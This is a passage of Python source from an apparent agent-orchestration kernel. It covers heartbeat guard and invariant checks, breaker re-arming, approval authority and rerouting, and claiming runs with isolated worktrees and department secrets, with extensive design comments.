        gate opened on a derived root could never re-arm: the check it re-arms on could not see the
        fault. The kernel writes the list; the probe reads it.

        Written on the class-check path because that is the kernel-side moment that already runs
        every heartbeat and already has the connection. Best-effort: a home that cannot take the
        write leaves the probe on its declared-list fallback rather than failing the check.
        """
        try:
            from holon.execution import isolation
            roots = sorted(str(r) for r in isolation.reach(self).get("reads") or [])
            if not roots:
                return
            path = self.home.root / "isolation" / "read-roots"
            body = "\n".join(roots) + "\n"
            # WRITE ONLY WHEN IT CHANGED. This runs every heartbeat; an unconditional rewrite is a
            # 5 KB file replaced every two minutes for a list that moves when the org does.
            try:
                if path.read_text() == body:
                    return
            except OSError:
                pass
            path.parent.mkdir(parents=True, exist_ok=True)
            tmp = path.with_suffix(".tmp")
            tmp.write_text(body)
            tmp.replace(path)
        except Exception:
            return

    def _class_check_triggers(self) -> list[dict]:
        """Run every `[breaker] class_checks` check the heartbeat is bound to.

        THE THIRD LOCK. `doctor breaker.unreleasable` names two reasons a gate cannot re-arm --
        `[breaker] class_checks` UNSET so `check_id` is NULL, and an empty `guards` table so nothing
        runs the check that did resolve. There is a third, structural: `enter_probing` has exactly
        one caller (`_rearm_gated`), and `_rearm_gated` is reached from exactly one place -- the
        `guards` loop below. A gate opened by a RUN failure never has a guards row, because
        `_register_guard` writes only from an INCIDENT's verified execute output carrying a `guard`
        field, and a run failure is not an incident with a fix. So the binding resolves, the gate
        records the name, and nothing ever runs it. Measured live 2026-11-24: a gate carrying
        `check_id` with 0 guards rows made `_guard_triggers()` return `[]`.

        The binding IS the statement that this check is the repair for this class, so it needs no
        incident, no fixer and no guards row to say so. This runs it.

        A FAILING class check deliberately does NOT open an incident per gate: it is estate-wide, so
        a broken boundary is ONE defect, not one per gated subject -- and the doctor's
        `breaker.unreleasable` row already carries the estate-wide fact.
        """
        self._write_reach_manifest()
        bound = (self.config.get("breaker", {}) or {}).get("class_checks", {}) or {}
        classes = (self.config.get("checks", {}) or {}).get("class", {}) or {}
        if not bound:
            return []
        out: list[dict] = []
        for failure_class, name in sorted(bound.items()):
            spec = classes.get(name)
            if not spec:
                # A name nothing runs. Reported once, as a doctor finding would be, rather than
                # silently skipped: this is the exact state the binding exists to prevent.
                out.append({"class_check": name, "failure_class": failure_class,
                            "error": f"[checks.class.{name}] does not exist: the binding is dead"})
                continue
            cmds = spec.get("commands") or []
            code, tail = 0, ""
            for cmd in cmds:
                c, t = self._exec(cmd, str(self.home.root), {}, float(spec.get("timeout") or 60))
                code, tail = (code or c), (tail or t)
            if not code:
                # A PASSING CLASS CHECK IS A REPAIR: every gate bound to it is re-armed.
                #
                # Directly, not through `_rearm_gated`: that method opens with
                # `if self.work.breaker is None: return`, and the gate TABLE is not the kernel's
                # Breaker object -- a gate can exist and be gated while `work.breaker` is None, so
                # delegating here re-armed nothing and returned success. Measured 2026-11-24: the
                # gate sat at `gated` with `check_id='reach'` and a passing bound check, and
                # `_rearm_gated` exited on the None before looking anything up.
                #
                # The gate's own statement of what must be repaired still binds, so the row's
                # `check_id` is matched rather than assumed: a class check clears only the gates
                # that name it.
                from holon.execution import breaker as _bk
                br = self.work.breaker or _bk.Breaker(self.wconn)
                for g in self.wconn.execute(
                        "SELECT subject_key, stage FROM automation_gates "
                        "WHERE check_id=? AND state='gated'", (name,)).fetchall():
                    br.enter_probing(g["subject_key"], g["stage"], check_passed=True, check=name)
                continue
            out.append({"class_check": name, "failure_class": failure_class,
                        "error": f"[checks.class.{name}] exited {code}: {tail.strip()[-300:]}"})
        return out

    def _guard_triggers(self) -> list[dict]:
        """K-2: registered guards run on the heartbeat like smoke checks; a failing one reopens its
        incident — a fixed defect is re-checked forever, not just remembered. A guard names a
        [checks.class] entry: the heartbeat runs the Chair's command in the fix's workdir, never
        shell an employee wrote."""
        out = []
        out.extend(self._class_check_triggers())
        for g in self.wconn.execute("SELECT * FROM guards").fetchall():
            cmds = ((self.config.get("checks") or {}).get("class") or {}).get(g["check"], {}).get("commands", [])
            w = self.work.get(g["work_id"])
            cwd = w.get("workdir") if w and w.get("workdir") and Path(w["workdir"]).is_dir() else str(self.home.root)
            code, tail = (0, "")
            if not cmds:
                code, tail = 1, f"[checks.class.{g['check']}] no longer exists: the guard is dead — " \
                                "reregister it or waive the incident"
            for cmd in cmds:
                c, t = self._exec(cmd, cwd, {}, g["timeout"] or 60)
                code, tail = (code or c, tail or t)
            if not code:
                # A PASSING GUARD IS A REPAIR, not merely an absence of news. The gate that named
                # this check is waiting for exactly this, and without the call it waited forever --
                # which is the same as having no gate, only quieter.
                self._rearm_gated(g["work_id"], g["check"])
                continue
            if code:
                r = self._incident(f"Incident: guard '{g['name']}' failed",
                                   f"The guard registered by the fix of {g['work_id']} "
                                   f"([checks.class.{g['check']}], run in {cwd}) exited {code}:\n```\n"
                                   f"{tail.strip()[-400:]}\n```\n"
                                   "This defect was fixed and verified once; it is back. Find what regressed, "
                                   "fix it, and the guard passing again closes this.")
                if r:
                    out.append(r)
        return out

    def _invariant_triggers(self) -> list[dict]:
        """U3 (bound invariants, 2026-11-14): a decision that names a [checks.class] runs on the
        heartbeat like a guard. A guard is registered by an incident's fix; an invariant is registered
        by the record that states it — so a lesson the organization wrote down is enforced from the
        moment it is written, not from the next incident. This is the same loop as _guard_triggers
        with a second source; a violation mints an incident whose title names the record, and the
        guard stays registered until the record is retired."""
        import re as _re
        from holon.integrity.lint import DIST as _dist_path
        out = []
        d = _dist_path / "docs" / "decisions"
        if not d.is_dir():
            return out
        for f in sorted(d.glob("AD-*.md")):
            head = f.read_text(errors="replace")[:2000]
            if not head.startswith("---"):
                continue
            fm = head.split("---", 2)[1]
            def _key(name):
                m = _re.search(rf"^{name}:\s*(.*)$", fm, _re.M)
                return (m.group(1).strip().strip('"').strip("'") if m else "")
            if _key("status") != "active":
                continue
            binding, subject = _key("binding"), _key("subject")
            if not binding or binding.startswith("test:"):
                continue          # a suite test is the release gate, not the heartbeat's
            cmds = ((self.config.get("checks") or {}).get("class") or {}).get(binding, {}).get("commands", [])
            if not cmds:
                # A binding whose class is gone is a corpus defect, not a runtime incident: the doctor's
                # ad.dead_binding reports it, and minting an incident per record per tick would make the
                # incident stream the noise the binding exists to remove.
                continue
            code, tail = 0, ""
            for cmd in cmds:
                c, tt = self._exec(cmd, str(self.home.root), {}, 120)
                code, tail = (code or c, tt or tail)
            # The other half of the loop: an invariant that holds again closes the incident its
            # violation opened, the same way the doctor's sweep closes a check that reads clean. Without
            # this the incident waits for a body to investigate a cause that is already gone, and the
            # queue fills with incidents nobody can fix.
            if not code:
                for t_ in self.wconn.execute(
                        "SELECT id FROM tasks WHERE task_class='incident' AND status='open' AND title=?",
                        (f"Incident: invariant {f.stem[:6]} violated",)).fetchall():
                    self.work._finish(self.work.get(t_[0]), "done",
                                      "the bound invariant holds again (the check reads clean)", actor="kernel")
                continue
            if code:
                r = self._incident(f"Incident: invariant {f.stem[:6]} violated",
                                   f"The decision {f.name} ({subject}) is violated: [checks.class.{binding}] "
                                   f"exited {code} in {self.home.root}:\n```\n{tail.strip()[-400:]}\n```\n"
                                   f"Restore the invariant, and the check passing again closes this.")
                if r:
                    out.append(r)
        return out

    # ── authority: narrowing applies at once, widening needs the approver the autonomy policy names ──
    def _approver_dept(self, approver: str) -> str | None:
        return self.org.employee(approver[4:])["dept"] if approver.startswith("emp:") else None

    def _earned_authority(self, approver: str, task_class: str | None) -> dict | None:
        pol = self.org.policy(self._approver_dept(approver))
        change = self.org.earned_authority_change(approver, task_class, pol["promote_after"], pol["auto_promote_cap"])
        if change:
            change.update(self.set_authority(change["approver"], change["task_class"], change["to"], change["reason"],
                                             requested_by="kernel"))
            # `set_authority` re-derives, so a demotion moves the rows it invalidated without a
            # second call here. MEASURED LIVE 2026-11-24 (the reason this is not left to the
            # caller): an audit `disagree` demoted the CEO on `improvement` from G3 to G2 and the
            # 108 grade-3 `improvement` approvals still named her with a ceiling of 2, so no one
            # could give the signature those rows waited for and nothing reported it.
        return change

    def _reroute_ready(self, rows: list, actor: str, why: str) -> list[dict]:
        """Re-derive the approver for the READY rows in `rows` from the CURRENT authority table.

        ONE reader, because there is one rule: `approver` is a snapshot written at mint by
        `resolve_approver`, and the authority table moves underneath it. A grant needs the rows
        that should now be theirs; a demotion needs the rows that must leave theirs. Both are the
        same question asked over a different row set, so both come through here -- the alternative
        is two copies of the author-lookup / resolve / event / write sequence, and the second copy
        is the one that drifts (measured in this file's own history: the grant half landed and the
        demotion half did not exist).

        `why` names the authority change in the row's own trail, so a moved approval says why.
        """
        moved = []
        for row in rows:
            work = self.work.get(row["parent_id"])
            author = None
            needs = self.work.needs(row["id"])
            if needs:
                body = self.work.output(needs[0])
                author = ((body or {}).get("body") or {}).get("author") if body else None
            # the ORG rule, not a second copy: `resolve_approver` walks HOD -> CEO -> Chair and
            # already refuses a self-approval
            new = self.org.resolve_approver(work, row["grade"], author)
            if new and new != row["approver"]:
                with write_txn(self.wconn):
                    self.wconn.execute("UPDATE tasks SET approver=?, updated_at=? WHERE id=?",
                                       (new, now(), row["id"]))
                    self.work._event("task", row["id"], row["approver"], new,
                                     f"re-routed {why}: G{row['grade']} now sits with {new} "
                                     f"(was {row['approver']})", actor=actor or "kernel")
                moved.append({"approval": row["id"], "grade": row["grade"],
                              "from": row["approver"], "to": new})
        return moved

    def reroute_approvals(self, actor: str | None = None) -> list[dict]:
        """Re-derive the approver for every READY approval from the current authority table.

        `approver` is written once, at mint, by `resolve_approver`. That is right for the moment a
        plan is raised and wrong forever after: when an HOD is granted G2, the plans already queued
        still name the Chair, because the column is a snapshot and nothing re-derives it.

        MEASURED LIVE 2026-11-24: the CEO was raised to G3 and eight HODs to G2, and the queue did
        not move -- 283 G2 and 107 G3 still read `approver='chair'`, 392 of 392. The authority
        change was real; every reader kept reading the frozen value.

        Returns one entry per row it moved. Only `ready` rows move: a `claimed` approval has an
        agent already working it, and moving the approver under a live claim would leave the claim
        pointing at someone who cannot sign it.
        """
        # A GRADE-NULL READY ROW IS NOT ROUTABLE, AND IT USED TO CRASH EVERY AUTHORITY CHANGE.
        # `resolve_approver` compares `grade` against every per-class ceiling, so a row raised
        # without one returns None and the comparison raises `TypeError: '>=' not supported between
        # instances of 'int' and 'NoneType'` -- from inside `set_authority`, which means the Chair's
        # grant, the kernel's earned loop and the audit judge's demotion all fail together on a row
        # whose grade was never written. The comparison is the caller's job, so the caller does not
        # offer it a row it cannot route: `doctor grade.unset` is the finding for such a row, and
        # leaving it out of the sweep is strictly better than crashing the whole sweep on it.
        # MEASURED 2026-11-26: the audit path (`judge_sample` -> `_earned_authority` ->
        # `set_authority`) raised this on a fixture whose sampled approval carried no grade, i.e.
        # a real code path was unreachable behind a crash that only a grade-less row can trigger.
        rows = self.wconn.execute(
            "SELECT id, parent_id, approver, grade FROM tasks "
            "WHERE stage='approve' AND status='ready' AND grade IS NOT NULL").fetchall()
        return self._reroute_ready(rows, actor, "after an authority change")

    def set_authority(self, approver: str, task_class: str, max_grade: int, reason: str,
                      requested_by: str | None = None, force: bool = False) -> dict:
        """The one way authority changes. The Chair sets it directly; for anyone else (including the kernel's
        earned-authority loop) a widening becomes a proposal for the approver the autonomy policy names,
        unless that policy is 'auto'. Nobody approves their own widening.

        `force` does not unlock anything the caller could not already do -- a Chair request applies at
        once either way. It records that the Chair chose the DIRECT route over the policy route, which is
        the only signal a reader has that this row was set by hand rather than proposed. Found by the
        round-148 review: `cmd_hr_authority` had been calling `org.set_authority` directly for the whole
        history of the table, so no widening ever recorded who asked for it or which route it took.
        """
        requested_by = requested_by or self.actor
        current = self.org.authority_of(approver, None if task_class == "*" else task_class)
        widen_approver = self.org.policy(self._approver_dept(approver))["widen_approver"]
        if requested_by == CHAIR or max_grade <= current or widen_approver == "auto":
            direct = requested_by == CHAIR and force
            note = reason + (f" (set directly by the Chair, {requested_by})" if direct
                              else f" (requested by {requested_by})" if requested_by != CHAIR
                              else f" (requested by {requested_by})")
            # THE RULE NOW LIVES IN THE PRIMITIVE, SO THIS CALL CARRIES WHO ASKED.
            # `Org.set_authority` refuses an unapproved widening on its own now; passing
            # `requested_by` tells it which asker this is, and this branch is reached only when the
            # widening was allowed -- Chair, or a department on the auto policy.
            self.org.set_authority(approver, task_class, max_grade, note, requested_by=requested_by)
            # A GRANT INVALIDATES ROWS THAT NAME SOMEONE ELSE. The grantee's new ceiling means
            # queued work addressed to the Chair (or to a lower ceiling) should move -- so the
            # rows to re-derive are NOT the ones naming the grantee, and a targeted query cannot
            # find them. Only the full re-derivation knows, which is why every writer calls it.
            return {"applied": True, "direct": direct,
                    "re_routed": self.reroute_approvals(actor=requested_by)}
        decider = CHAIR
        ceo = self.org.ceo()
        if widen_approver == "ceo" and ceo and approver_ref(ceo["id"]) not in (approver, requested_by):
            decider = approver_ref(ceo["id"])
        approval = self.work.propose(
            title=f"Widen authority: {approver} on {task_class} G{current} -> G{max_grade}",
            intent=f"{reason}. Requested by {requested_by}.",
            steps=f"On approval the kernel sets {approver}'s approval authority for task class '{task_class}' "
                  f"from G{current} to G{max_grade}. Review: {approver}'s record (holon hr review), audit samples.",
            apply={"kind": "authority", "approver": approver, "task_class": task_class, "max_grade": max_grade,
                   "reason": f"{reason} (approved proposal)"},
            approver=decider, grade=max_grade, task_class="authority-change", dept=EXECUTIVE, author=requested_by)
        return {"applied": False, "proposal": approval["id"], "approver": decider}

    def _apply_status(self, a: dict) -> None:
        e = self.org.employee(a["employee_id"])
        self.wconn.execute("UPDATE employees SET status=? WHERE id=?", (a["status"], e["id"]))
        self.org._event("employee", e["id"], e["status"], a["status"], a.get("reason", "approved proposal"))

    def judge_sample(self, ref: str, verdict: str, note: str) -> dict:
        """The Chair re-judges a sampled employee approval; a disagreement costs the approver authority."""
        if verdict not in ("agree", "disagree"):
            raise ValueError("verdict must be agree or disagree")
        approval = self.work.get(ref)
        if approval["stage"] != "approve":
            approval = self.work.resolve_approval(ref)
        row = self.wconn.execute("SELECT * FROM audit_samples WHERE task_id=?", (approval["id"],)).fetchone()
        if row is None:
            raise LookupError(f"{ref} is not an audit sample")
        with write_txn(self.wconn):
            self.wconn.execute("UPDATE audit_samples SET verdict=?, note=?, judged_at=? WHERE task_id=?",
                               (verdict, note, now(), approval["id"]))
        change = self._earned_authority(row["approver"], approval.get("task_class")) if verdict == "disagree" else None
        return {"approval": approval["id"], "verdict": verdict, "authority_change": change}

    def audit_samples(self, pending_only: bool = True) -> list[dict]:
        q = ("SELECT a.*, t.grade, w.title FROM audit_samples a JOIN tasks t ON t.id=a.task_id "
             "JOIN tasks w ON w.id=t.parent_id" + (" WHERE a.verdict IS NULL" if pending_only else "")
             + " ORDER BY a.sampled_at")
        return [dict(r) for r in self.wconn.execute(q)]

    # ── communication ─────────────────────────────────────────────────────
    def request(self, sender: str, dept: str, title: str, intent: str, **kw) -> dict:
        """A cross-department ask: becomes work in that department (its head shapes it) and a message to it."""
        work = self.work.add_work(title, intent, dept=dept, source="agent" if sender != CHAIR else CHAIR,
                                  requested_by=sender, **kw)
        self.work.post_message(sender, f"dept:{self.org.dept(dept)['slug']}", f"Request: {title}\n\n{intent}",
                               kind="request", task_id=work["id"])
        return work

    def inbox(self, ref: str) -> list[dict]:
        refs = [ref]
        if ref.startswith("emp:"):
            e = self.org.employee(ref[4:])
            refs += [f"dept:{e['dept']}", "org"]
        return self.work.messages(to_refs=refs)

    # ── claiming ──────────────────────────────────────────────────────────
    def claim(self, stage: str | list[str] | None = None, employee_id: str | None = None,
              driver: str | None = None, task_id: str | None = None,
              max_running: int | None = None) -> Claimed | None:
        who, emp = self.claimant(employee_id)
        stages = [stage] if isinstance(stage, str) else (stage or list(who.stages))
        if emp:
            missing = [s for s in stages if s not in emp["stages"]]
            if isinstance(stage, str) and missing:
                raise TransitionError(f"{emp['name']} ({employee_id}) has no role that performs the '{stage}' stage")
        token, token_hash = security.new_token()
        got = self.work.claim(who, stages, driver or (emp["driver"] if emp else None), task_id, token_hash,
                              exclude_depts=self.over_budget() + self.smoke_blocked(), max_running=max_running,
                              exclude_tasks=self.backed_off())
        if got is None:
            return None
        node, run = got
        work = self.work.work_of(node)
        try:   # G8: only the acting stage carries a department's secrets — a missing key file
            # must refuse an execute, never stop an observer from looking
            secrets_env = self._dept_secrets(self._dept_slug(node["dept_id"])) if node["stage"] == "execute" else {}
        except ValueError as e:   # a secret that cannot be read refuses the run, never runs it empty
            self.work.release(run["id"], "failed", f"secret refused: {e}")
            return None
        pb = self.playbook_of(work) if node["stage"] in ("plan", "execute", "verify") else None
        if pb and node["stage"] == "execute":
            with write_txn(self.wconn):
                self.wconn.execute("UPDATE tasks SET playbook=?, playbook_version=? WHERE id=?",
                                   (pb["name"], pb["version"], work["id"]))
        if node["stage"] == "execute" and self._dept_slug(node["dept_id"]):
            self._snapshot_skills(run["id"], self._dept_slug(node["dept_id"]))
        extra = []
        if pb:
            extra.append((f"Playbook: {pb['name']} v{pb['version']} (how this job is done and judged)",
                          pb["protocol"] + "\n\n### Rubric\n\n" + "\n".join(f"- {c}" for c in pb["rubric"])))
        if work.get("task_class") == "objective" and node["stage"] in ("plan", "retro"):
            extra.append(("Objective", OBJECTIVE_PLAN if node["stage"] == "plan" else OBJECTIVE_REVIEW))
            extra.append(("Objective dashboard", self.objective_dashboard(work["id"])))
        if node["stage"] in ("plan", "shape", "retro"):
            others = [d for d in self.org.depts() if d["id"] != work.get("dept_id")]
            if others:
                extra.append(("Other departments (what each is for)", "\n".join(
                    f"- `{d['slug']}`: {d.get('mission') or d['name']}" for d in others)
                    + "\n\nWork another department should do is a child with its `dept` (in a decomposition) or "
                      "`$holon msg request <dept> …`; its head shapes it."))
        if node["stage"] in ("retro", "repair") and work.get("dept_id"):
            # G0 split the department review into its own queue (`repair`), and this gate said
            # `stage == "retro"` -- so the review's brief silently STOPPED carrying the numbers while
            # its intent still said "which are in your brief". A brief that names evidence it does
            # not carry is the defect this comment was written to prevent, reintroduced by the rename.
            # The review is TOLD to review the department's numbers, and an observe stage cannot run
            # the command that prints them: the fence is 31 POSIX read tools with no `holon` in it.
            # So the numbers travel with the brief -- the same fact the kernel already computed to
            # decide the review was due. A retro that obeys its protocol is not refused for it.
            extra.append(("The department's numbers (what this review is about)",
                          _metric_brief(self.metrics(self._dept_slug(work["dept_id"])))))
        slug = self._dept_slug(node["dept_id"])
        # DEPARTMENT SECTIONS ARE BUDGETED, NOT APPENDED. These were concatenated after
        # `compile_context` had already capped its 24,000 characters, so their bytes were
        # never counted, never truncated, and never visible in `memory.context_log` -- a
        # brief could exceed the budget the kernel claims to enforce.
        dept_sections: list[tuple[str, str]] = []
        entrypoints = [e for e in (self.dept_entrypoints(slug) if slug else []) if e["exists"]]
        if entrypoints:
            dept_sections.append((
                "What this department runs",
                "Declared entry points — invoke one with "
                f"`holon dept run {slug} <name>` rather than guessing a path:\n\n"
                + "\n".join(
                    f"- `{e['name']}` — `holon dept run {slug} {e['name']}`"
                    + (f" — {e['help']}" if e["help"] else "")
                    + (f"\n  defaults: {' '.join(e['args'])}" if e.get("args") else "")
                    for e in entrypoints)))
        if self.classes_for(slug) and node["stage"] in ("shape", "plan", "retro"):
            dept_sections.append((
                "Task classes",
                f"New or split work in {slug or 'the organization'} uses one of: "
                + ", ".join(f"`{c}`" for c in self.classes_for(slug)) + "."))
        if node["stage"] == "plan":
            dept_sections.append(("Grade floor (computed by the kernel)",
                                  self._grade_floor_section(self.work.work_of(node), slug, employee_id)))
        md, _ = compile_context(self.home, self.work, self.memory, node["id"],
                                budget=int(self.config["context"]["budget_chars"]), run_id=run["id"],
                                recall_floor=int(self.config["context"]["recall_floor_chars"]),
                                unread_cap=int(self.config["context"].get("unread_cap") or 0),
                                employee=emp, predecessors=self.org.predecessors(emp["id"]) if emp else None,
                                extra=[*extra, *dept_sections])
        scope = self.scope(slug)
        plan_out = None
        if node["stage"] == "execute":
            approved = self.work.approved_plan(node["parent_id"] or node["id"])
            plan_out = (approved or {}).get("output", {}).get("body") if approved else None
        iso_cfg = self.config.get("isolation") or {}
        brief_node = node
        if node["stage"] == "execute" and work.get("workdir"):
            from holon.execution import command_ledger, workspace
            if iso_cfg.get("path_claims") and plan_out and plan_out.get("writes"):
                try:
                    reg = workspace.PathClaimRegistry(self.home.runtime_dir / "claims.sqlite3")
                    reg.acquire_many(work["workdir"], plan_out["writes"], owner=run["id"],
                                     ttl_s=float(vocab.LEASE_S.get("execute", 3600)))
                except workspace.PathClaimConflict as e:
                    self.work.release(run["id"], "failed", f"path claim conflict: {e}")
                    return None
            if iso_cfg.get("worktrees") and workspace.is_git_repo(work["workdir"]):
                try:
                    wt = workspace.create_isolated_worktree(
                        work["workdir"], run["id"], self.home.runtime_dir)
                    brief_node = {**node, "workdir": wt["cwd"]}
                    run_dir = self.home.run_dir(run["id"])
                    run_dir.mkdir(parents=True, exist_ok=True)
                    (run_dir / "worktree.json").write_text(json.dumps(wt, indent=2))
                    # The CHECK phase sees the work by work id, not run id, so the
                    # isolated root is reachable from both sides of the run.
                    with write_txn(self.wconn):
                        self.wconn.execute("INSERT OR REPLACE INTO settings VALUES (?, ?)",
                                           (f"work_workdir:{work['id']}", wt["cwd"]))
                except workspace.WorkspaceError:
                    pass  # non-worktree checkout fallback when git worktree creation fails
            # FREEZE THE REPOSITORY THE RUN WAS CLAIMED INTO. The submit below may arrive from a
            # different process (the harness's own `holon submit`, MCP, the broker), and nothing
            # compared the directory it was written in against the one the work was claimed in:
            # a body pointed at a sibling checkout could submit against a repository it never
            # claimed. One settings row per run, because the kernel already owns `settings` and a
            # column would be a migration for a value that dies with the run.
            try:
                # BIND THE TREE THE RUN ACTUALLY WRITES IN. This froze the shared
                # repository root while the body was editing the isolated worktree,
                # so the scope gate could never see a drift it was built to catch.
                bound = command_ledger.bind_workspace_scope(brief_node.get("workdir") or work["workdir"])
            except (command_ledger.WorkspaceScopeError, OSError):
                bound = None      # a workdir that is not there yet: nothing to freeze
            if bound:
                with write_txn(self.wconn):
                    self.wconn.execute("INSERT OR REPLACE INTO settings VALUES (?, ?)",
                                       (f"run_scope:{run['id']}", json.dumps(bound, sort_keys=True)))
        if not self.readonly:
            pol, allowance = self._cumulative_budget(slug)
            if pol is not None and allowance is not None:
                self.budget_ledger.reserve(f"dept:{slug}", run["id"], allowance)
        policy_doc = run_policy.compile_policy(
            brief_node, work, scope, plan_out,
            run_policy.per_run_budget(self.config, slug, emp["id"] if emp else None))
        bdir = briefs.build(self.home, run, brief_node, md, self.skills, slug, emp,
                            self.identity(emp["id"]) if emp else None, token, scope=scope,
                            policy=policy_doc, secrets=secrets_env)
        # **WHAT THIS RUN HAD IN SCOPE, AS ROWS.** The auditor's first question is "which bricks
        # were exercised today", and nothing could answer it: the ledger records that a stage ran,
        # not which capabilities were on offer. The brief lists them, and reconstructing the answer
        # from 2,231 briefs a day is not an answer. One insert per offered unit, in the same
        # transaction as the run.
        #
        # AND THAT IS NOW TRUE. `Work.claim`'s `write_txn` had already CLOSED by the time this ran,
        # so the closure was a bare `executemany` on an autocommit connection: ~7.5 rows per run
        # (18,000 over 2,400 runs) became ~7.5 separate write transactions per claim, each taking
        # the WAL write lock -- and a crash between the insert and `set_run_paths` left a `running`
        # run with a partial closure and no `brief_path`. The comment asserted an atomicity the code
        # did not have. `capabilities_for` reads and the rows now write inside one transaction with
        # the run paths that follow them. The closure writes through `work.conn` -- the
        # connection `Work.claim` already used -- so the transaction is opened there rather than on
        # `wconn`: two connections writing one SQLite file in WAL would take the lock twice.
        with write_txn(self.work.conn):
            self._record_capabilities(run["id"], slug)
        if self.isolation:
            isolation.share_run_dir(bdir, self.isolation["agent_user"])
        self.work.set_run_paths(run["id"], str(bdir), str(bdir / "driver.log"))
        # THE CLAIM HANDS BACK THE NODE THE BRIEF DESCRIBED. Returning the
        # un-isolated `node` made `run_driver` guard and run in the shared checkout
        # while the brief told the body to work in the worktree.
        return Claimed(run=self.work.get_run(run["id"]), node=brief_node, brief_dir=bdir, token=token, employee=emp)

    def _run_workdir(self, run_id: str | None, work: dict | None) -> str | None:
        """The directory this run's work actually lives in.

        One resolver, because the isolation layer had five answers: witnesses and
        `[checks]` verified the shared root while the body edited a worktree. The
        work-keyed settings row is the durable pointer (a check phase knows the work
        id, not the run id); `worktree.json` is the per-run record and the fallback.
        """
        work_id = (work or {}).get("id")
        if work_id:
            row = self.wconn.execute("SELECT value FROM settings WHERE key=?",
                                     (f"work_workdir:{work_id}",)).fetchone()
            if row and row[0] and Path(row[0]).is_dir():
                return row[0]
        if run_id:
            wt = self.home.run_dir(run_id) / "worktree.json"
            try:
                info = json.loads(wt.read_text())
                cwd = info.get("cwd")
                if cwd and Path(cwd).is_dir():
                    return cwd
            except (OSError, ValueError):
                pass
        return (work or {}).get("workdir")

    def _cleanup_stale_worktrees(self) -> list[str]:
        """Collect worktrees whose run is terminal: the terminal paths cannot all know.

        `submit` collects its own worktree after promotion, but a run that timed out,
        was abandoned or crashed never reaches that code. The run branches are kept
        (unmerged work is history); only the checkouts are removed, so the disk and
        git's worktree metadata stop growing with every dead run.
        """
        root = self.home.runtime_dir / "worktrees"
        if not root.is_dir():
            return []
        from holon.execution import workspace
        removed: list[str] = []
        for d in sorted(root.iterdir()):
            if not d.is_dir():
                continue
            run_id = d.name
            row = self.wconn.execute("SELECT status FROM runs WHERE id=?", (run_id,)).fetchone()
            if row is not None and row["status"] == "running":
                continue
            info: dict = {"repo": "", "worktree": str(d), "branch": f"holon/run-{run_id}"}
            try:
                info = json.loads((self.home.run_dir(run_id) / "worktree.json").read_text())
            except (OSError, ValueError):
                pass
            try:
                workspace.cleanup_worktree(info)
                removed.append(run_id)
            except workspace.WorkspaceError:
                continue
        return removed

    def _record_capabilities(self, run_id: str, slug: str | None) -> None:
        """Write the run's capability closure, so "what was exercised" is a query and not a
        reconstruction.

        The closure is the same call the brief renders (`units.capabilities_for`), so the rows and
        the document cannot disagree: one predicate, two readers. The version is denormalised on
        purpose -- the row records what was offered at that moment, and a later re-version must not
        rewrite history.
        """
        from holon.bylaws import units as units_mod
        try:
            offered = units_mod.capabilities_for(self.work.conn, slug)
        except sqlite3.Error:
            # The one expected failure: an instance whose migrations have not run has no
            # `run_capabilities` to write to. A blanket `except Exception` hid every other fault
            # behind the same silence, and an audit table that silently stops recording reads as
            # "nothing ran" rather than "the recording broke" -- which is the worse of the two.
            # `cap audit` counts the runs with no rows, so the gap is visible from the data.
            return
        if not offered:
            return
        self.work.conn.executemany(
            "INSERT OR IGNORE INTO run_capabilities (run_id, unit, version) VALUES (?,?,?)",
            [(run_id, u["slug"], u.get("version")) for u in offered])

    def _dept_secrets(self, slug: str | None) -> dict[str, str]:
        """G8: a department's secrets, resolved from 0600 key files into the run's environment at
        claim — the value never lives in config, never in a message, never in Notion. A key file
        that cannot be read raises: the run is refused with the reason instead of running with an
        empty string, and the repeated refusal reaches the Chair as a failing stage."""
        refs = ((self.config.get("secrets") or {}).get("dept") or {}).get(slug) or {} if slug else {}
        out = {}
        for var, path in sorted(refs.items()):
            p = Path(path).expanduser()
            try:
                out[var] = p.read_text().strip()
            except OSError as e:
                raise ValueError(f"{var} for dept '{slug}': cannot read {p} "
                                 f"({e.strerror or e}) — fix the file or the config, then claim again") from None
        return out

    def _grade_floor_section(self, work: dict, slug: str | None, author: str | None) -> str:
        """What the kernel will compute for a plan of this work, so a planner never has to derive it."""
        reach = self.scope(slug)
        g = grading.grade_plan(self.wconn, work, {"grade": "G0"}, self.config, reach=reach["roots"],
                              read_only_reach=reach["read_roots"])
        approver = self.org.resolve_approver(work, g["floor"], author)
        inside = ", ".join(f"`{p}`" for p in ([work["workdir"]] if work.get("workdir") else [])
                             + reach["roots"]) or "none"
        return (f"Before your plan's own effects, the floor is **G{g['floor']}**:\n"
                + "".join(f"- {r}\n" for r in g["reasons"] if "planner proposed" not in r)
                + f"\nIt rises to G2 for external effects, a decomposition or a `skill:` write; to G2 (G3 when the "
                f"department has a reach) for writes outside {inside}; to G3 for sensitive paths. "
                f"At G{g['floor']} the plan goes to `{approver}`. Propose your own grade from the planner skill's "
                "`references/grading.md`; the effective grade is the higher of the two. `assignee` names the "
                "employee who executes; leave it out and the department's executors claim it.\n")

    def _read_trajectory(self, run_id: str) -> dict | None:
        """trajectory.json (H4): the run's ordered steps — thought summary, tool, arguments digest,
        outcome — compacted for the gold standard. Absent or malformed: dropped, never fatal;
        the trajectory steers the next run, the result decides this one."""
        try:
            text = isolation.read_agent_file(self.home.run_dir(run_id) / "trajectory.json")
            return self.work.compact_trajectory(json.loads(text)) if text else None
        except (json.JSONDecodeError, isolation.IsolationError, ValueError):
            return None

    def _run_usage(self, run: dict, env: dict) -> dict | None:
        """H-04: what the run consumed, for every stage. The harness's own measurement
        (`<run dir>/usage.json`) wins over the envelope's claim (§11); a build neither of them
        names falls back to the driver's build_cmd so H10's pass rates always group by something."""
        u: dict = {}
        try:
            text = isolation.read_agent_file(self.home.run_dir(run["id"]) / "usage.json")
            if text:
                f = json.loads(text)
                if isinstance(f, dict):
                    u = {k: f[k] for k in ("tokens_in", "tokens_out", "cost", "tool_calls", "duration_s", "build")
                         if f.get(k) is not None}
        except (json.JSONDecodeError, isolation.IsolationError, ValueError):
            pass
        e = env.get("usage") if isinstance(env.get("usage"), dict) else {}
        for k in ("tokens_in", "tokens_out", "cost", "tool_calls", "duration_s", "build"):
            if u.get(k) is None and e.get(k) is not None:
                u[k] = e[k]
        if u.get("build") is None and run.get("driver"):
            build = self._driver_build(run["driver"])
            if build:
                u["build"] = build
        return u or None

    def _driver_build(self, driver_name: str) -> str | None:
        """The harness build that ran (H10): the driver's build_cmd, run once per driver per
        process and cached. A cheap version-reporting command; a driver without one, or a
        failing one, reports no build."""
